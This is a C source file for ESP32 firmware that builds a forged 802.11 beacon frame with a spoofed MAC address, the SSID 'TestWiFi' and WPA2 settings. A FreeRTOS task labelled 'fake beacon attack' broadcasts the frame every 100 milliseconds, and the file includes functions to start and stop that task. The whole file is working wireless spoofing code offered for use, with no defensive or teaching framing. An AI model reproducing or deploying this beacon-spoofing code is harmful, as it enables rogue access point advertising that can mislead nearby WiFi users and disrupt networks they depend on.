#include "fake_beacon.h"

TaskHandle_t fake_beacon_task_handle = NULL;
int fake_beacon_continue = 0;

uint8_t beacon_raw[] = {
  0x80, 0x00, 0x00, 0x00,  // beacon frame control and duration
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,  // destination address (broadcast)
  0x00, 0x11, 0x22, 0x33, 0x44, 0x55,  // source address (fake MAC address)
  0x00, 0x11, 0x22, 0x33, 0x44, 0x55,  // BSSID (same as source address)
  0x10, 0x00,  // sequence control
  0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08,  // timestamp
  0x64, 0x00,  // beacon interval (explaination: 0x0064 = 100 TU, which is 102.4 ms; 1 TU = 1.024 ms. Therefore, AP transmits beacon every 102.4 ms)
  0x31, 0x04,  // capability information 

  // SSID IE (information element)
  // Every IE has a 1-byte ID, 1-byte length, and then the value. The SSID IE has ID 0, and the length is the length of the SSID string.
  0x00, 0x08,
  0x54, 0x65, 0x73, 0x74, 0x57, 0x69, 0x46, 0x69,

  // Supported Rates IE
  0x01, 0x08,
  0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c,

  // DS Parameter Set (Channel 6)
  0x03, 0x01, 0x06,

  // TIM IE
  0x05, 0x04,
  0x00, 0x01, 0x00, 0x00,

  // ERP Information
  0x2a, 0x01, 0x04,

  // Extended Supported Rates
  0x32, 0x04,
  0x0c, 0x12, 0x18, 0x60,

  // RSN (WPA2)
  0x30, 0x18,
  0x01, 0x00,
  0x00, 0x0f, 0xac, 0x04,
  0x01, 0x00,
  0x00, 0x0f, 0xac, 0x04,
  0x01, 0x00,
  0x00, 0x0f, 0xac, 0x02,
  0x00, 0x00,

  // Vendor Specific IE
  0xdd, 0x09,
  0x00, 0x10, 0x18,
  0x02, 0x00, 0x00, 0x00, 0x00, 0x00
};

void attack() {
  while (fake_beacon_continue) { // Use the control flag
    if (xSemaphoreTake(wifi_mutex, portMAX_DELAY) == pdTRUE) {
      esp_err_t ret = esp_wifi_80211_tx(WIFI_IF_STA, beacon_raw, sizeof(beacon_raw), 0);
      xSemaphoreGive(wifi_mutex); // Release the mutex
      if (ret != ESP_OK) {
        ESP_LOGE("ATTACK", "Failed to send raw 802.11 frame: %s", esp_err_to_name(ret));
      }
    }
    vTaskDelay(pdMS_TO_TICKS(100));
  }
  fake_beacon_task_handle = NULL;
  vTaskDelete(NULL);
}

void start_fake_beacon() {
  if (fake_beacon_task_handle == NULL) {
    fake_beacon_continue = 1;
    BaseType_t result = xTaskCreate(
      (TaskFunction_t) attack,
      "fake beacon attack",
      4096,
      NULL,
      5,
      &fake_beacon_task_handle
    );

    if (result == pdPASS) {
      ESP_LOGI("TASK", "fake beacon task started");
    } else {
      ESP_LOGI("TASK", "fake beacon task failed to start");
    }
  } else {
    ESP_LOGI("TASK", "fake beacon task is already running");
  }
}

void stop_fake_beacon() {
  if (fake_beacon_task_handle != NULL) {
    fake_beacon_continue = 0;
    ESP_LOGI("TASK", "fake beacon task ended");
  } else {
    ESP_LOGI("TASK", "fake beacon task is not running");
  }
}

